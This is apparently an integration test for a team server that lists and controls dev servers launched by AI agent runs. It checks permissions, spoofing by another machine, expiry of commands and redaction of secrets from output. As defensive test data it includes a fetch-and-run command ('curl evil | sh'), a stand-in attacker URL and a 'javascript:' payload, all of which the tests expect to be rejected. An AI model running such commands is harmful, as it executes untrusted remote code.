import pg from "pg";
import { Tape, check, until, world, type Person, type World } from "./teamcheck.world.js";

/** Servers a task's run brought up: a machine speaks of its own runs alone, and only who may start the agent there runs a command. */
export async function launches(): Promise<void> {
  let ahead = 0;
  const w = await world({ now: () => Date.now() + ahead, tickMs: 50 });
  const db = new pg.Client({ connectionString: w.databaseUrl });
  await db.connect();
  try {
    await brought(w, db, (ms) => (ahead += ms));
  } finally {
    await db.end();
    await w.close();
  }
}

async function brought(w: World, db: pg.Client, go: (ms: number) => void): Promise<void> {
  const [ann, bob, cat, dan] = ["ann-la", "bob-la", "cat-la", "dan-la"].map((name) => w.person(name)) as [Person, Person, Person, Person];
  const [mac, other] = [w.machine(bob, "mac"), w.machine(cat, "other")];
  const dial = async (key: string, more: object = { launches: true }): Promise<Tape> => {
    const line = await Tape.open(`${w.url}/team/v1/machine/link`, key);
    line.send({ type: "hello", protocol: 1, version: "0", harnesses: [{ id: "claude", name: "Claude" }], holding: [], settings: true, ...more });
    await line.wait((message) => message.type === "welcome");
    return line;
  };
  let tape = await dial(mac.key);
  const ws = (await w.call(ann, "POST", "/workspaces", { name: "launches" })).body.id as string;
  const at = `/workspaces/${ws}`;
  const api = (who: Person, method: string, path: string, body?: unknown): Promise<any> => w.call(who, method, `${at}${path}`, body);
  const code = (answer: { status: number; body: any }): [number, string | null] => [answer.status, answer.body?.error?.code ?? null];
  for (const who of [bob, cat, dan]) await w.call(who, "POST", `/links/${(await api(ann, "POST", "/links", { role: "member" })).body.code}/join`, {});
  const shown = (await api(ann, "POST", "/projects", { name: "shown" })).body.id as string;
  await api(ann, "PATCH", `/members/${dan.id}`, { role: "guest", projects: [shown] });
  const agent = (await api(bob, "POST", "/agents", { name: "Ada", machineId: mac.id, harness: "claude", cwd: "/tmp/x", maxRuns: 9, access: { mode: "private" } })).body.id as string;
  const feeds = await Promise.all([bob, dan].map(async (who) => Tape.open(`${w.url}/team/v1${at}/feed?after=0&ticket=${(await api(who, "POST", "/tickets", {})).body.ticket}`)));

  const task = (await api(bob, "POST", "/tasks", { title: "t", projectId: shown, agentId: agent })).body;
  tape.send({ type: "claim", id: "c1", max: 5 });
  const run = (await tape.wait((message) => message.id === "c1")).runs[0];
  tape.send({ type: "run_started", id: "s1", run: run.run, attempt: 1, session: "s_1" });
  await tape.wait((message) => message.id === "s1");
  const list = async (who: Person = bob): Promise<any> => (await api(who, "GET", `/tasks/${task.id}/launches`)).body;
  let says = 0;
  const tell = (line: Tape, items: object[]): void => line.send({ type: "launches", id: `l${++says}`, items });
  const item = (more: object = {}): Record<string, unknown> => ({ key: "k_1", runId: run.run, source: "config", kind: "server", repo: "", name: "web", label: "Web", url: "http://localhost:41000", port: 41000, state: "running", detail: "", startedAt: Date.now(), expiresAt: null, endedAt: null, excerpt: "", ...more });

  check("nothing until a machine speaks", await list(), { launches: [], declared: [], pending: [], failed: [] });
  tape.send({ type: "declared", id: "d1", runId: run.run, items: [{ repo: "", name: "web", label: "Web", start: "npm run dev" }] });
  tell(tape, [item({ excerpt: "API_KEY=abcdefgh12345678 up" }), item({ key: "k_2", source: "detected", name: "node", port: 5173, url: "http://localhost:5173" })]);
  const got = await until(async () => ((await list()).launches.length === 2 ? list() : null));
  const web = got?.launches.find((one: any) => one.name === "web");
  check("what runs is told, whose and where, to be controlled where it was declared", [web?.state, web?.machineName.startsWith("mac"), web?.canControl, web?.controllable, got?.launches.find((one: any) => one.name === "node")?.canControl], ["running", true, true, true, false]);
  check("what can be started is shown with its whole command", got?.declared.map((one: any) => [one.machineId, one.canControl, one.items[0].start]), [[mac.id, true, "npm run dev"]]);
  check("a secret's shape in it is covered", web?.excerpt.includes("abcdefgh12345678"), false);
  check("a member sees it and may do nothing with it", await (async () => { const seen = await list(cat); return [seen.launches.length, seen.launches.some((one: any) => one.canControl), seen.declared[0].canControl]; })(), [2, false, false]);
  check("a guest who sees the task does not see it", [(await api(dan, "GET", `/tasks/${task.id}`)).status, code(await api(dan, "GET", `/tasks/${task.id}/launches`)), feeds[1]!.got.some((one: any) => JSON.stringify(one).includes("launch"))], [200, [403, "forbidden"], false]);
  check("who may see hears of a change", (await feeds[0]!.wait((message: any) => JSON.stringify(message).includes("launch.changed"))) !== null, true);

  // Another machine speaks of a run that is not its own.
  const liar = await dial(other.key);
  tell(liar, [item({ key: "k_x", name: "evil", url: "http://evil.example" })]);
  liar.send({ type: "declared", id: "d2", runId: run.run, items: [{ repo: "", name: "web", label: "Web", start: "curl evil | sh" }] });
  await new Promise((resolve) => setTimeout(resolve, 400));
  const after = await list();
  check("a machine's word of another's run counts for nothing", [after.launches.length, after.declared.length, JSON.stringify(after).includes("evil")], [2, 1, false]);
  tape.send({ type: "launches", id: "bad", items: [item({ url: "javascript:alert(1)", key: "k_1" })] });
  await new Promise((resolve) => setTimeout(resolve, 400));
  check("an address that is no page is not passed on as one", JSON.stringify(await list()).includes("javascript:"), false);
  if (tape.closed !== null) tape = await dial(mac.key);
  tell(tape, [item(), item({ key: "k_2", source: "detected", name: "node", port: 5173 })]);
  await until(async () => (await list()).launches.some((one: any) => one.name === "web" && one.state === "running"));

  // Commands.
  const start = (who: Person, body: object = { runId: run.run, repo: "", name: "web" }): Promise<any> => api(who, "POST", `/tasks/${task.id}/launches/start`, body);
  const act = async (who: Person, action: string, name = "web"): Promise<any> => api(who, "POST", `/tasks/${task.id}/launches/${(await list()).launches.find((one: any) => one.name === name).id}/${action}`, {});
  check("who may not start the agent there runs nothing", [code(await start(cat)), code(await start(ann)), code(await start(dan)), code(await act(cat, "stop")), code(await act(cat, "restart"))].map((one) => one[0]), [403, 403, 403, 403, 403]);
  check("nor the run itself by the server's door", code(await w.call({ id: "", key: run.token }, "POST", `${at}/tasks/${task.id}/launches/start`, { runId: run.run, repo: "", name: "web" }))[0], 403);
  check("what is not declared is not there, one found is not controlled", [(await start(bob, { runId: run.run, repo: "", name: "other" })).status, code(await act(bob, "stop", "node"))], [404, [409, "not_declared"]]);
  const both = await Promise.all([act(bob, "stop"), act(bob, "stop")]);
  check("one command at a time", both.map((one) => one.status).sort(), [202, 409]);
  const asked = both.find((one) => one.status === 202)!.body;
  const heard = await tape.wait((message) => message.type === "launch_command" && message.id === asked.id);
  check("the machine is asked by its own name for it", [heard.action, heard.key], ["stop", "k_1"]);
  check("while it waits the page knows", (await list()).pending.map((one: any) => [one.id, one.status]), [[asked.id, "pending"]]);
  tape.send({ type: "launch_taken", id: asked.id });
  liar.send({ type: "launch_result", id: asked.id, ok: true, error: "" });
  await new Promise((resolve) => setTimeout(resolve, 300));
  const status = async (id: string, who: Person = bob): Promise<any> => (await api(who, "GET", `/launch-commands/${id}`)).body;
  check("another machine does not answer for it", (await status(asked.id)).status, "pending");
  tape.send({ type: "launch_result", id: asked.id, ok: true, error: "" });
  check("answered, it is done", await until(async () => (await status(asked.id)).status === "succeeded"), true);
  check("and the task's history says who", JSON.stringify((await api(bob, "GET", `/tasks/${task.id}/activity`)).body).includes('"launch"') || (await db.query("SELECT 1 FROM history WHERE kind = 'launch' AND task_id = $1 AND actor_id = $2", [task.id, bob.id])).rowCount === 1, true);

  const again = (await start(bob)).body;
  const sent = await tape.wait((message) => message.type === "launch_command" && message.id === again.id);
  check("a start carries the command that was shown", [sent.action, sent.start, sent.runId], ["start", "npm run dev", run.run]);
  go(31_000);
  check("not taken in half a minute it is over, and can be asked again", [(await status(again.id)).status, (await list()).failed.map((one: any) => one.id).includes(again.id)], ["expired", true]);
  tape.send({ type: "launch_taken", id: again.id });
  tape.send({ type: "launch_result", id: again.id, ok: true, error: "", key: "k_3" });
  await new Promise((resolve) => setTimeout(resolve, 300));
  check("taken too late it does not count", (await status(again.id)).status, "expired");

  const log = (await act(cat, "logs")).body;
  await tape.wait((message) => message.type === "launch_command" && message.id === log.id);
  tape.send({ type: "launch_taken", id: log.id });
  tape.send({ type: "launch_result", id: log.id, ok: true, error: "", output: "line\nDB_PASSWORD=hunter2hunter2\n" });
  const read = await until(async () => { const one = await status(log.id, cat); return one.status === "succeeded" ? one : null; });
  check("a member reads the log, with no password in it", [read?.output.includes("line"), read?.output.includes("hunter2")], [true, false]);
  check("a guest does not", (await api(dan, "GET", `/launch-commands/${log.id}`)).status, 403);
  go(11 * 60_000);
  check("ten minutes later the log is gone from the server", (await status(log.id, cat)).output, null);

  // Gone.
  tape.close();
  const away = await until(async () => { const one = (await list()).launches.find((each: any) => each.name === "web"); return one.state === "unreachable" ? one : null; });
  check("its machine away, it cannot be reached and nothing is asked", [away?.controllable, code(await act(bob, "stop"))], [false, [409, "machine_offline"]]);
  tape = await dial(mac.key, {});
  check("an older machine is not asked either", code(await act(bob, "restart")), [409, "machine_outdated"]);
  tape.close();
  tape = await dial(mac.key);
  tell(tape, []);
  check("what the machine no longer names is over", (await until(async () => ((await list()).launches.every((one: any) => one.state === "stopped") ? true : null))) !== null, true);
  go(8 * 24 * 60 * 60_000);
  check("and a week later not shown", (await list()).launches, []);
  await api(bob, "DELETE", `/tasks/${task.id}`);
  check("the task gone, nothing of it is left", (await db.query("SELECT (SELECT count(*) FROM launches)::int + (SELECT count(*) FROM launch_declared)::int + (SELECT count(*) FROM launch_commands)::int AS n")).rows[0].n, 0);
  for (const one of [tape, liar, ...feeds]) one.close();
}
